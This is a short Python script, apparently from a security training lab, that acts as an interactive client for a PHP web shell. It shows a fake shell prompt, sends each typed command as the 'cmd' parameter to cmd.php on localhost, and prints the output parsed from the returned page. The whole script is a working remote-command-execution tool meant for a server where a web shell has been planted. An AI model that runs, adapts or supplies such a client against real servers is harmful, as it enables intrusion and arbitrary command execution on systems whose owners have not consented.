import requests
from bs4 import BeautifulSoup

url = 'http://127.0.0.1/cmd.php'


while True:
    CMD = input('[soldesk@localhost ~] $')
    params = {'cmd' : CMD}
    resp = requests.get(url, params=params)

    soup = BeautifulSoup(resp.text, 'html.parser')
    # print(soup.pre.string.strip())
    output = soup.pre.string
    print(output.lstrip())